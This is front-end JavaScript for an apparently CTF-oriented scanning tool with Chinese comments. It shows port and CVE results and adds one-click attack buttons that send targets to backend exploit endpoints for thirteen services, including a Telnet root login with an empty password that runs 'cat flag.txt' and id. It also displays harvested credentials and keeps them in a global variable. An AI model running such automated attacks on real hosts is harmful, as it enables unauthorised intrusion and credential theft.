const hostElements = {
  webModeBtn: document.getElementById('webModeBtn'),
  hostModeBtn: document.getElementById('hostModeBtn'),
  scanForm: document.getElementById('scanForm'),
  hostScanForm: document.getElementById('hostScanForm'),
  hostResultsPanel: document.getElementById('hostResultsPanel'),
  hostStartBtn: document.getElementById('hostStartBtn'),
  hostStopBtn: document.getElementById('hostStopBtn'),
  hostTarget: document.getElementById('hostTarget'),
  scanMode: document.getElementById('scanMode'),
  enableServiceDetection: document.getElementById('enableServiceDetection'),
  enableOSDetection: document.getElementById('enableOSDetection'),
  enableCVEScan: document.getElementById('enableCVEScan'),
  enableWebScan: document.getElementById('enableWebScan'),
  enableSubdomainEnum: document.getElementById('enableSubdomainEnum'),
  enableDirectoryBrute: document.getElementById('enableDirectoryBrute'),
  enableCredentialTest: document.getElementById('enableCredentialTest'),
  enableExploit: document.getElementById('enableExploit'),
  hostTargetValue: document.getElementById('hostTargetValue'),
  hostStatusValue: document.getElementById('hostStatusValue'),
  hostOSValue: document.getElementById('hostOSValue'),
  hostDurationValue: document.getElementById('hostDurationValue'),
  scanPhases: document.getElementById('scanPhases'),
  portsList: document.getElementById('portsList'),
  servicesList: document.getElementById('servicesList'),
  hostLogList: document.getElementById('hostLogList'),
  portCount: document.getElementById('portCount'),
  serviceCount: document.getElementById('serviceCount')
};

// 模式切换
function switchScanMode(mode) {
  if (mode === 'web') {
    hostElements.webModeBtn.classList.add('active');
    hostElements.hostModeBtn.classList.remove('active');
    hostElements.scanForm.style.display = 'block';
    hostElements.hostScanForm.style.display = 'none';
    hostElements.hostResultsPanel.style.display = 'none';
    document.querySelector('.results-panel').style.display = 'block';
    document.querySelector('.progress-panel').style.display = 'block';
  } else if (mode === 'host') {
    hostElements.webModeBtn.classList.remove('active');
    hostElements.hostModeBtn.classList.add('active');
    hostElements.scanForm.style.display = 'none';
    hostElements.hostScanForm.style.display = 'block';
    hostElements.hostResultsPanel.style.display = 'block';
    document.querySelector('.results-panel').style.display = 'none';
    document.querySelector('.progress-panel').style.display = 'none';
  }
}

// 初始化模式切换按钮
hostElements.webModeBtn.addEventListener('click', () => switchScanMode('web'));
hostElements.hostModeBtn.addEventListener('click', () => switchScanMode('host'));

// 主机扫描表单提交
hostElements.hostScanForm.addEventListener('submit', async (e) => {
  e.preventDefault();

  if (hostScanState.isScanning) {
    addHostLog('warn', '扫描正在进行中');
    return;
  }

  const target = hostElements.hostTarget.value.trim();
  if (!target) {
    addHostLog('error', '请输入目标主机');
    return;
  }

  // ========================================
  // 清除旧数据（修复问题2）
  // ========================================
  clearHostScanResults();

  // 构建扫描配置
  const config = {
    scan_mode: hostElements.scanMode.value,
    enable_service_detection: hostElements.enableServiceDetection.checked,
    enable_os_detection: hostElements.enableOSDetection.checked,
    enable_cve_scan: hostElements.enableCVEScan.checked,
    enable_web_scan: hostElements.enableWebScan.checked,
    enable_subdomain_enum: hostElements.enableSubdomainEnum.checked,
    enable_directory_brute: hostElements.enableDirectoryBrute.checked,
    enable_credential_test: hostElements.enableCredentialTest.checked,
    enable_exploit: hostElements.enableExploit.checked
  };

  try {
    addHostLog('info', `开始扫描目标: ${target}`);
    hostElements.hostStartBtn.disabled = true;
    hostElements.hostStopBtn.disabled = false;
    hostScanState.isScanning = true;
    hostScanState.currentTarget = target;  // 保存当前目标

    // 更新主机信息
    hostElements.hostTargetValue.textContent = target;
    hostElements.hostStatusValue.textContent = '扫描中...';
    hostElements.hostStatusValue.className = 'host-info-value host-status';

    // 发起扫描请求
    const response = await fetch(`${API_BASE}/api/host-scan/start`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ target, config })
    });

    if (!response.ok) {
      throw new Error(`HTTP ${response.status}: ${response.statusText}`);
    }

    const data = await response.json();
    hostScanState.currentScanId = data.scan_id;

    addHostLog('success', `扫描已启动，ID: ${data.scan_id}`);

    // 连接WebSocket接收实时更新
    connectHostScanWebSocket(data.scan_id);

    // 轮询获取扫描结果
    pollHostScanResults(data.scan_id);

  } catch (error) {
    addHostLog('error', `启动扫描失败: ${error.message}`);
    hostElements.hostStartBtn.disabled = false;
    hostElements.hostStopBtn.disabled = true;
    hostScanState.isScanning = false;
  }
});

// 停止主机扫描
hostElements.hostStopBtn.addEventListener('click', async () => {
  if (!hostScanState.currentScanId) return;

  try {
    const response = await fetch(`${API_BASE}/api/host-scan/${hostScanState.currentScanId}/stop`, {
      method: 'POST'
    });

    if (response.ok) {
      addHostLog('info', '扫描已停止');
      stopHostScan();
    }
  } catch (error) {
    addHostLog('error', `停止扫描失败: ${error.message}`);
  }
});

// 连接主机扫描WebSocket
function connectHostScanWebSocket(scanId) {
  const wsUrl = `${WS_BASE}//${window.location.host}/ws/host-scan/${scanId}`;

  try {
    hostScanState.ws = new WebSocket(wsUrl);

    hostScanState.ws.onopen = () => {
      addHostLog('info', 'WebSocket连接已建立');
    };

    hostScanState.ws.onmessage = (event) => {
      try {
        const data = JSON.parse(event.data);
        handleHostScanEvent(data);
      } catch (error) {
        console.error('解析WebSocket消息失败:', error);
      }
    };

    hostScanState.ws.onerror = (error) => {
      addHostLog('warn', 'WebSocket连接错误');
    };

    hostScanState.ws.onclose = () => {
      addHostLog('info', 'WebSocket连接已关闭');
    };

  } catch (error) {
    addHostLog('warn', `WebSocket连接失败: ${error.message}`);
  }
}

// 处理主机扫描事件
async function handleHostScanEvent(event) {
  switch (event.type) {
    case 'status_change':
      addHostLog('info', `状态变更: ${event.data.status}`);
      break;

    case 'phase_change':
      updateScanPhase(event.data.phase, event.data.message);
      addHostLog('info', `${event.data.message}`);
      break;

    case 'host_discovery':
      const status = event.data.status === 'up' ? '在线' : '离线';
      hostElements.hostStatusValue.textContent = status;
      hostElements.hostStatusValue.className = `host-info-value host-status ${event.data.status}`;
      addHostLog('info', `主机状态: ${status}`);
      break;

    case 'port_found':
      addPortToList(event.data);
      addHostLog('success', `发现开放端口: ${event.data.port}/${event.data.protocol}`);
      break;

    case 'service_detected':
      // 更新端口列表中的版本信息
      updatePortVersion(event.data.port, event.data.service, event.data.version);
      addHostLog('success', `检测到服务: ${event.data.service} ${event.data.version || ''}`);
      break;

    case 'os_detected':
      hostElements.hostOSValue.textContent = `${event.data.os_name} (${event.data.confidence}%)`;
      addHostLog('success', `检测到操作系统: ${event.data.os_name}`);
      break;

    case 'scan_complete':
      addHostLog('success', `扫描完成！耗时: ${event.data.duration.toFixed(2)}秒`);
      // 获取最终结果
      await fetchFinalHostScanResults(hostScanState.currentScanId);
      stopHostScan();
      break;

    case 'scan_error':
      addHostLog('error', `扫描错误: ${event.data.error}`);
      stopHostScan();
      break;
  }
}

// 更新扫描阶段
function updateScanPhase(phase, message) {
  const phaseMap = {
    'host_discovery': 'host_discovery',
    'port_scan': 'port_scan',
    'service_detection': 'service_detection',
    'os_detection': 'os_detection'
  };

  const phaseElement = hostElements.scanPhases.querySelector(`[data-phase="${phaseMap[phase]}"]`);
  if (phaseElement) {
    // 移除所有阶段的active状态
    hostElements.scanPhases.querySelectorAll('.phase-item').forEach(item => {
      item.classList.remove('active');
    });

    // 设置当前阶段为active
    phaseElement.classList.add('active');
    phaseElement.querySelector('.phase-status').textContent = '进行中';

    // 标记之前的阶段为completed
    let currentFound = false;
    hostElements.scanPhases.querySelectorAll('.phase-item').forEach(item => {
      if (item === phaseElement) {
        currentFound = true;
      } else if (!currentFound) {
        item.classList.add('completed');
        item.classList.remove('active');
        item.querySelector('.phase-status').textContent = '已完成';
      }
    });
  }
}

// 添加端口到列表
function addPortToList(portData) {
  if (hostElements.portsList.querySelector('.empty-state')) {
    hostElements.portsList.innerHTML = '';
  }

  // 获取当前扫描的目标IP
  const currentTarget = hostScanState.currentTarget || hostElements.hostTargetValue?.textContent || '';

  // 判断是否是可攻击的端口（全部实现）
  const attackablePorts = {
    21: { name: 'FTP', type: 'ftp' },
    22: { name: 'SSH', type: 'ssh' },
    23: { name: 'Telnet', type: 'telnet' },
    135: { name: 'MSRPC', type: 'msrpc' },
    139: { name: 'NetBIOS', type: 'netbios' },
    445: { name: 'SMB', type: 'smb' },
    1433: { name: 'MSSQL', type: 'mssql' },
    3306: { name: 'MySQL', type: 'mysql' },
    3389: { name: 'RDP', type: 'rdp' },
    5432: { name: 'PostgreSQL', type: 'postgresql' },
    5985: { name: 'WinRM', type: 'winrm' },
    6379: { name: 'Redis', type: 'redis' },
    27017: { name: 'MongoDB', type: 'mongodb' }
  };

  const isAttackable = attackablePorts[portData.port];
  const attackButton = isAttackable ? `
    <button class="btn btn-danger btn-small attack-port-btn" 
            onclick="attackPort(${portData.port}, '${isAttackable.type}', '${isAttackable.name}', '${currentTarget}')"
            style="margin-left: 10px;">
      🔥 一键攻击
    </button>
  ` : '';

  // 构建服务信息显示（包含版本）
  let serviceDisplay = portData.service || 'unknown';
  if (portData.version && portData.version.trim()) {
    serviceDisplay += ` <span style="color: #94a3b8; font-size: 12px;">(${escapeHtml(portData.version)})</span>`;
  }

  const portItem = document.createElement('div');
  portItem.className = 'port-item';
  portItem.innerHTML = `
    <div class="port-info">
      <span class="port-number">${portData.port}</span>
      <span class="port-protocol">${portData.protocol}</span>
      <span class="port-service">${serviceDisplay}</span>
      ${attackButton}
    </div>
    <div id="attackResult${portData.port}" style="display: none; margin-top: 10px; padding: 10px; background: rgba(0,0,0,0.3); border-radius: 4px;"></div>
  `;

  hostElements.portsList.appendChild(portItem);

  // 更新计数
  const count = hostElements.portsList.querySelectorAll('.port-item').length;
  hostElements.portCount.textContent = count;
}

// 更新端口版本信息
function updatePortVersion(port, serviceName, version) {
  // 查找对应端口的元素
  const portItems = hostElements.portsList.querySelectorAll('.port-item');

  for (const item of portItems) {
    const portNumber = item.querySelector('.port-number');
    if (portNumber && parseInt(portNumber.textContent) === port) {
      // 找到对应的端口，更新服务信息
      const serviceSpan = item.querySelector('.port-service');
      if (serviceSpan) {
        let serviceDisplay = serviceName || 'unknown';
        if (version && version.trim()) {
          serviceDisplay += ` <span style="color: #94a3b8; font-size: 12px;">(${escapeHtml(version)})</span>`;
        }
        serviceSpan.innerHTML = serviceDisplay;
      }
      break;
    }
  }
}


// 轮询获取扫描结果
async function pollHostScanResults(scanId) {
  const pollInterval = setInterval(async () => {
    if (!hostScanState.isScanning) {
      clearInterval(pollInterval);
      return;
    }

    try {
      const response = await fetch(`${API_BASE}/api/host-scan/${scanId}/results`);
      if (!response.ok) return;

      const result = await response.json();

      // 更新服务列表
      if (result.services && result.services.length > 0) {
        updateServicesList(result.services);
      }

      // 更新漏洞列表
      if (result.vulnerabilities && result.vulnerabilities.length > 0) {
        updateVulnerabilitiesList(result.vulnerabilities);
      }

      // 更新漏洞统计
      if (result.total_vulnerabilities !== undefined) {
        document.getElementById('vulnCountHost').textContent = result.total_vulnerabilities;
      }

      // 更新扫描时长
      if (result.duration) {
        hostElements.hostDurationValue.textContent = `${result.duration.toFixed(2)}秒`;
      }

      // 检查是否完成
      if (result.status === 'completed' || result.status === 'failed' || result.status === 'stopped') {
        clearInterval(pollInterval);
        stopHostScan();
      }

    } catch (error) {
      console.error('轮询结果失败:', error);
    }
  }, 2000);
}

// 更新服务列表
function updateServicesList(services) {
  if (hostElements.servicesList.querySelector('.empty-state')) {
    hostElements.servicesList.innerHTML = '';
  }

  hostElements.servicesList.innerHTML = '';

  services.forEach(service => {
    const serviceItem = document.createElement('div');
    serviceItem.className = 'service-item';
    serviceItem.innerHTML = `
      <div class="service-header">
        <span class="service-name">${service.service_name}</span>
        <span class="service-port">端口 ${service.port}</span>
      </div>
      <div class="service-details">
        <div class="service-version">版本: ${service.version || 'unknown'}</div>
        ${service.banner ? `<div class="service-banner">${escapeHtml(service.banner)}</div>` : ''}
        ${service.ssl_enabled ? '<div>🔒 SSL/TLS 已启用</div>' : ''}
      </div>
    `;

    hostElements.servicesList.appendChild(serviceItem);
  });

  // 更新计数
  hostElements.serviceCount.textContent = services.length;
}

// 更新漏洞列表
function updateVulnerabilitiesList(vulnerabilities) {
  const vulnList = document.getElementById('vulnerabilitiesList');

  if (vulnList.querySelector('.empty-state')) {
    vulnList.innerHTML = '';
  }

  vulnList.innerHTML = '';

  vulnerabilities.forEach((vuln, index) => {
    const vulnItem = document.createElement('div');
    vulnItem.className = `vuln-item ${vuln.severity || 'medium'}`;

    const severityText = {
      'critical': '严重',
      'high': '高危',
      'medium': '中危',
      'low': '低危',
      'info': '信息'
    }[vuln.severity] || vuln.severity;

    // 检查是否有exploit可用
    const hasExploits = vuln.exploits_available || false;
    const exploitButton = hasExploits ? `
      <button class="btn btn-danger btn-small exploit-btn" onclick="showExploitOptions('${vuln.cve_id}', ${index})" style="margin-top: 10px;">
        🔥 一键利用
      </button>
    ` : '';

    vulnItem.innerHTML = `
      <div class="vuln-header">
        <span class="vuln-type">${vuln.cve_id || vuln.type || 'CVE'}</span>
        <span class="vuln-severity ${vuln.severity}">${severityText}</span>
      </div>
      <div class="vuln-description">${escapeHtml(vuln.description || vuln.name || '未知漏洞')}</div>
      ${vuln.affected_service ? `<div class="vuln-location">影响服务: ${vuln.affected_service}</div>` : ''}
      ${vuln.cvss_score ? `<div class="vuln-cvss">CVSS评分: ${vuln.cvss_score}</div>` : ''}
      ${exploitButton}
      <div id="exploitResult${index}" style="display: none; margin-top: 10px;"></div>
    `;

    vulnList.appendChild(vulnItem);
  });

  // 更新计数
  document.getElementById('vulnCountHost').textContent = vulnerabilities.length;
}

// 停止主机扫描
function stopHostScan() {
  hostScanState.isScanning = false;
  hostElements.hostStartBtn.disabled = false;
  hostElements.hostStopBtn.disabled = true;

  if (hostScanState.ws) {
    hostScanState.ws.close();
    hostScanState.ws = null;
  }

  // 标记所有阶段为完成
  hostElements.scanPhases.querySelectorAll('.phase-item.active').forEach(item => {
    item.classList.remove('active');
    item.classList.add('completed');
    item.querySelector('.phase-status').textContent = '已完成';
  });
}

// 添加主机扫描日志
function addHostLog(type, message) {
  if (hostElements.hostLogList.querySelector('.empty-state')) {
    hostElements.hostLogList.innerHTML = '';
  }

  const logEntry = document.createElement('div');
  logEntry.className = `log-entry ${type}`;

  const time = new Date().toLocaleTimeString('zh-CN', { hour12: false });
  const icon = {
    'info': 'ℹ️',
    'success': '✅',
    'warn': '⚠️',
    'error': '❌'
  }[type] || 'ℹ️';

  logEntry.textContent = `[${time}] ${icon} ${message}`;

  hostElements.hostLogList.appendChild(logEntry);
  hostElements.hostLogList.scrollTop = hostElements.hostLogList.scrollHeight;
}

// HTML转义函数
function escapeHtml(text) {
  const div = document.createElement('div');
  div.textContent = text;
  return div.innerHTML;
}

// 标签页切换（主机扫描）
document.querySelectorAll('.tabs .tab').forEach(tab => {
  tab.addEventListener('click', () => {
    const tabName = tab.dataset.tab;
    const panel = tab.closest('.panel');

    // 移除所有active类
    panel.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    panel.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));

    // 添加active类
    tab.classList.add('active');
    const content = panel.querySelector(`#${tabName}Tab`);
    if (content) {
      content.classList.add('active');
    }
  });
});

console.log('主机扫描模式已加载');

// ========================================
// 清除扫描结果（修复问题2）
// ========================================
function clearHostScanResults() {
  // 清除端口列表
  hostElements.portsList.innerHTML = '<div class="empty-state">暂无开放端口</div>';
  hostElements.portCount.textContent = '0';

  // 清除服务列表
  hostElements.servicesList.innerHTML = '<div class="empty-state">暂无服务信息</div>';
  hostElements.serviceCount.textContent = '0';

  // 清除漏洞列表
  const vulnList = document.getElementById('vulnerabilitiesList');
  if (vulnList) {
    vulnList.innerHTML = '<div class="empty-state">暂无漏洞</div>';
  }
  document.getElementById('vulnCountHost').textContent = '0';

  // 清除日志（保留"开始扫描"日志）
  // hostElements.hostLogList.innerHTML = '';

  // 重置主机信息
  hostElements.hostStatusValue.textContent = '-';
  hostElements.hostStatusValue.className = 'host-info-value';
  hostElements.hostDurationValue.textContent = '-';

  console.log('已清除旧扫描结果');
}

// ========================================
// 端口攻击功能
// ========================================

// 攻击指定端口
async function attackPort(port, type, serviceName, targetIP) {
  // 直接使用传入的IP
  const target = targetIP;
  const resultDiv = document.getElementById(`attackResult${port}`);

  if (!target) {
    alert('无法获取目标IP，请重新扫描');
    return;
  }

  resultDiv.style.display = 'block';
  resultDiv.innerHTML = `<div class="loading">🔄 正在攻击 ${target}:${port} (${serviceName})...</div>`;

  try {
    let result;

    switch (type) {
      case 'telnet':
        result = await attackTelnet(target, port);
        break;
      case 'ftp':
        result = await attackFTP(target, port);
        break;
      case 'ssh':
        result = await attackSSH(target, port);
        break;
      case 'mysql':
      case 'postgresql':
      case 'mssql':
        result = await attackDatabase(target, port, type);
        break;
      case 'redis':
        result = await attackRedis(target, port);
        break;
      case 'mongodb':
        result = await attackMongoDB(target, port);
        break;
      case 'smb':
        result = await attackSMB(target, port);
        break;
      case 'rdp':
        result = await attackRDP(target, port);
        break;
      case 'msrpc':
        result = await attackMSRPC(target, port);
        break;
      case 'netbios':
        result = await attackNetBIOS(target, port);
        break;
      case 'winrm':
        result = await attackWinRM(target, port);
        break;
      default:
        result = { success: false, message: '暂不支持此协议的自动攻击' };
    }

    displayAttackResult(resultDiv, result, serviceName);

  } catch (error) {
    resultDiv.innerHTML = `<div class="error">❌ 攻击失败: ${error.message}</div>`;
  }
}

// Telnet攻击
async function attackTelnet(host, port) {
  const response = await fetch(`${API_BASE}/api/telnet/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      username: 'root',
      password: '',
      commands: ['cat flag.txt', 'whoami', 'id', 'uname -a']
    })
  });

  const result = await response.json();
  // 添加host和port信息
  result.host = host;
  result.port = port;
  return result;
}

// FTP攻击（弱密码）
async function attackFTP(host, port) {
  const response = await fetch(`${API_BASE}/api/ftp/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  // 添加host和port信息
  result.host = host;
  result.port = port;
  return result;
}

// SSH攻击（弱密码）
async function attackSSH(host, port) {
  const response = await fetch(`${API_BASE}/api/ssh/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  // 添加host和port信息
  result.host = host;
  result.port = port;
  return result;
}

// 数据库攻击（弱密码）
async function attackDatabase(host, port, dbType) {
  const response = await fetch(`${API_BASE}/api/database/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      db_type: dbType,
      timeout: 10
    })
  });

  const result = await response.json();
  // 添加host和port信息
  result.host = host;
  result.port = port;
  return result;
}

// Redis攻击（端口6379）
async function attackRedis(host, port) {
  const response = await fetch(`${API_BASE}/api/nosql/redis/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      db_type: 'redis',
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// MongoDB攻击（端口27017）
async function attackMongoDB(host, port) {
  const response = await fetch(`${API_BASE}/api/nosql/mongodb/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      db_type: 'mongodb',
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// SMB攻击（端口445）
async function attackSMB(host, port) {
  const response = await fetch(`${API_BASE}/api/windows/smb/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// RDP攻击（端口3389）
async function attackRDP(host, port) {
  const response = await fetch(`${API_BASE}/api/windows/rdp/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// MSRPC攻击（端口135）
async function attackMSRPC(host, port) {
  const response = await fetch(`${API_BASE}/api/windows/msrpc/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// NetBIOS攻击（端口139）
async function attackNetBIOS(host, port) {
  const response = await fetch(`${API_BASE}/api/windows/netbios/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// WinRM攻击（端口5985）
async function attackWinRM(host, port) {
  const response = await fetch(`${API_BASE}/api/windows/winrm/exploit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      host,
      port,
      timeout: 10
    })
  });

  const result = await response.json();
  result.host = host;
  result.port = port;
  return result;
}

// 显示攻击结果
function displayAttackResult(resultDiv, result, serviceName) {
  if (result.success) {
    let html = `<div class="success">✅ ${serviceName} 攻击成功!</div>`;

    // FLAG (Telnet)
    if (result.flag) {
      html += `<div class="flag-result">🚩 FLAG: <code>${result.flag}</code></div>`;
    }

    // 凭据
    if (result.credentials) {
      html += `<div class="credentials">
        🔑 凭据: ${result.credentials.username} / ${result.credentials.password}
        ${result.credentials.note ? `<span style="color: #fbbf24; margin-left: 10px;">(${result.credentials.note})</span>` : ''}
      </div>`;

      // 保存凭据到全局变量，供交互式界面使用
      window.lastAttackCredentials = {
        host: result.host || hostScanState.currentTarget,
        port: result.port,
        username: result.credentials.username,
        password: result.credentials.password,
        serviceName: serviceName
      };
      
      // 保存完整的攻击结果（包含共享列表等）
      window.lastAttackResult = result;
    }

    // 服务版本信息（显眼位置）
    if (result.version) {
      html += `<div style="margin-top: 10px; padding: 10px; background: rgba(168, 85, 247, 0.15); border-radius: 4px; border-left: 3px solid #a855f7;">
        <strong>📌 服务版本:</strong> <span style="color: #a855f7; font-family: monospace; font-size: 14px;">${escapeHtml(result.version)}</span>
      </div>`;
    }

    // 操作系统类型（SYST命令结果）
    if (result.os_type) {
      html += `<div style="margin-top: 10px; padding: 10px; background: rgba(34, 197, 94, 0.15); border-radius: 4px; border-left: 3px solid #22c55e;">
        <strong>🖥️ 操作系统:</strong> <span style="color: #22c55e; font-family: monospace; font-size: 14px;">${escapeHtml(result.os_type)}</span>
        <span style="font-size: 11px; color: #94a3b8; margin-left: 10px;">(通过SYST命令获取)</span>
      </div>`;
    }

    // Banner信息
    if (result.banner) {
      html += `<details style="margin-top: 8px;">
        <summary style="cursor: pointer; font-size: 12px; color: #94a3b8;">查看Banner</summary>
        <pre style="font-size: 11px; color: #94a3b8; margin-top: 5px; padding: 8px; background: rgba(0,0,0,0.2); border-radius: 4px;">${escapeHtml(result.banner)}</pre>
      </details>`;
    }

    // 添加交互式操作按钮
    const interactiveButtons = getInteractiveButtons(serviceName, result);
    if (interactiveButtons) {
      html += interactiveButtons;
    }

    // FTP文件列表
    if (result.files && result.files.length > 0) {
      html += `<div class="ftp-files" style="margin-top: 10px; padding: 10px; background: rgba(59, 130, 246, 0.1); border-radius: 4px;">
        <strong>📁 文件列表 (${result.files.length}个):</strong>
        <ul style="margin: 5px 0; padding-left: 20px; max-height: 150px; overflow-y: auto;">
          ${result.files.map(f => `<li style="font-family: monospace; font-size: 12px;">${escapeHtml(f)}</li>`).join('')}
        </ul>
      </div>`;
    }

    // 数据库列表
    if (result.databases && result.databases.length > 0) {
      html += `<div class="db-list" style="margin-top: 10px; padding: 10px; background: rgba(34, 197, 94, 0.1); border-radius: 4px;">
        <strong>🗄️ 数据库列表 (${result.databases.length}个):</strong>
        <ul style="margin: 5px 0; padding-left: 20px; max-height: 150px; overflow-y: auto;">
          ${result.databases.map(db => `<li style="font-family: monospace; font-size: 12px;">${escapeHtml(db)}</li>`).join('')}
        </ul>
      </div>`;
    }

    // 数据库版本（如果没有在上面显示）
    if (result.version && !result.banner && (serviceName === 'MySQL' || serviceName === 'PostgreSQL' || serviceName === 'MSSQL')) {
      html += `<div style="margin-top: 8px; font-size: 12px; color: #94a3b8;">
        <strong>版本:</strong> ${escapeHtml(result.version)}
      </div>`;
    }

    // MSRPC端点列表
    if (result.endpoints && result.endpoints.length > 0) {
      html += `<div class="msrpc-endpoints" style="margin-top: 10px; padding: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px;">
        <strong>🔍 MSRPC端点 (${result.endpoints.length}个):</strong>
        <ul style="margin: 5px 0; padding-left: 20px; max-height: 200px; overflow-y: auto;">
          ${result.endpoints.map(ep => {
        if (ep.error) {
          return `<li style="font-family: monospace; font-size: 11px; color: #ef4444;">${escapeHtml(ep.error)}</li>`;
        }
        return `<li style="font-family: monospace; font-size: 11px;">
              <strong>UUID:</strong> ${escapeHtml(ep.uuid || 'N/A')}<br>
              <strong>Binding:</strong> ${escapeHtml(ep.binding || 'N/A')}
              ${ep.annotation ? `<br><strong>注释:</strong> ${escapeHtml(ep.annotation)}` : ''}
            </li>`;
      }).join('')}
        </ul>
      </div>`;
    }

    // NetBIOS信息
    if (result.netbios_data) {
      const nbData = result.netbios_data;
      if (nbData.success && nbData.names && nbData.names.length > 0) {
        html += `<div class="netbios-names" style="margin-top: 10px; padding: 10px; background: rgba(34, 197, 94, 0.1); border-radius: 4px;">
          <strong>🏷️ NetBIOS名称 (${nbData.names.length}个):</strong>
          ${nbData.workgroup ? `<div style="margin: 5px 0; color: #22c55e;"><strong>工作组:</strong> ${escapeHtml(nbData.workgroup)}</div>` : ''}
          <ul style="margin: 5px 0; padding-left: 20px; max-height: 150px; overflow-y: auto;">
            ${nbData.names.map(name => `<li style="font-family: monospace; font-size: 11px;">
              <strong>${escapeHtml(name.name)}</strong> - Type: ${escapeHtml(name.type)}
            </li>`).join('')}
          </ul>
        </div>`;
      } else if (nbData.error) {
        html += `<div style="margin-top: 8px; font-size: 12px; color: #fbbf24;">
          ⚠️ NetBIOS查询: ${escapeHtml(nbData.error)}
        </div>`;
      }
    }

    // NetBIOS共享列表
    if (result.shares) {
      if (Array.isArray(result.shares) && result.shares.length > 0) {
        html += `<div class="netbios-shares" style="margin-top: 10px; padding: 10px; background: rgba(59, 130, 246, 0.1); border-radius: 4px;">
          <strong>📂 共享文件夹 (${result.shares.length}个):</strong>
          <ul style="margin: 5px 0; padding-left: 20px; max-height: 150px; overflow-y: auto;">
            ${result.shares.map(share => {
          if (typeof share === 'string') {
            return `<li style="font-family: monospace; font-size: 12px;">${escapeHtml(share)}</li>`;
          } else {
            return `<li style="font-family: monospace; font-size: 11px;">
                  <strong>${escapeHtml(share.name)}</strong>
                  ${share.comment ? ` - ${escapeHtml(share.comment)}` : ''}
                  ${share.type ? ` (Type: ${share.type})` : ''}
                </li>`;
          }
        }).join('')}
          </ul>
        </div>`;
      } else if (result.shares.error) {
        html += `<div style="margin-top: 8px; font-size: 12px; color: #fbbf24;">
          ⚠️ 共享枚举: ${escapeHtml(result.shares.error)}
          ${result.shares.recommendation ? `<br><span style="font-size: 11px;">${escapeHtml(result.shares.recommendation)}</span>` : ''}
        </div>`;
      }
    }

    // RDP/MSRPC/NetBIOS的攻击建议
    if (result.potential_attacks && result.potential_attacks.length > 0) {
      html += `<div class="potential-attacks" style="margin-top: 10px; padding: 10px; background: rgba(239, 68, 68, 0.1); border-radius: 4px;">
        <strong>⚠️ 潜在攻击向量:</strong>
        <ul style="margin: 5px 0; padding-left: 20px;">
          ${result.potential_attacks.map(attack => `<li style="font-size: 11px; color: #ef4444;">${escapeHtml(attack)}</li>`).join('')}
        </ul>
      </div>`;
    }

    // 下一步建议
    if (result.next_steps && result.next_steps.length > 0) {
      html += `<div class="next-steps" style="margin-top: 10px; padding: 10px; background: rgba(59, 130, 246, 0.1); border-radius: 4px;">
        <strong>💡 下一步建议:</strong>
        <ol style="margin: 5px 0; padding-left: 20px;">
          ${result.next_steps.map(step => `<li style="font-size: 11px; color: #3b82f6;">${escapeHtml(step)}</li>`).join('')}
        </ol>
      </div>`;
    }

    // 工具建议（RDP等）
    if (result.tools && result.tools.length > 0) {
      html += `<div class="tools" style="margin-top: 10px; padding: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px;">
        <strong>🔧 推荐工具:</strong>
        <ul style="margin: 5px 0; padding-left: 20px;">
          ${result.tools.map(tool => `<li style="font-family: monospace; font-size: 11px; color: #a855f7;">${escapeHtml(tool)}</li>`).join('')}
        </ul>
      </div>`;
    }

    // SSH系统信息
    if (result.system_info && Object.keys(result.system_info).length > 0) {
      html += `<div class="system-info" style="margin-top: 10px; padding: 10px; background: rgba(168, 85, 247, 0.1); border-radius: 4px;">
        <strong>💻 系统信息:</strong>
        <ul style="margin: 5px 0; padding-left: 20px;">
          ${Object.entries(result.system_info).map(([key, value]) =>
        `<li style="font-family: monospace; font-size: 12px;"><strong>${key}:</strong> ${escapeHtml(value)}</li>`
      ).join('')}
        </ul>
      </div>`;
    }

    // Telnet输出
    if (result.output) {
      html += `<details style="margin-top: 10px;">
        <summary style="cursor: pointer;">查看完整输出</summary>
        <pre style="max-height: 200px; overflow-y: auto; background: #000; padding: 10px; margin-top: 5px;">${escapeHtml(result.output)}</pre>
      </details>`;
    }

    // 消息
    if (result.message) {
      html += `<div style="margin-top: 8px; font-size: 12px; color: #94a3b8;">
        ${escapeHtml(result.message)}
      </div>`;
    }

    resultDiv.innerHTML = html;
  } else {
    resultDiv.innerHTML = `<div class="error">❌ 攻击失败: ${result.error || result.message || '未知错误'}</div>`;
  }
}

// 获取交互式操作按钮
function getInteractiveButtons(serviceName, result) {
  const buttons = [];

  // Telnet/SSH - Web Shell
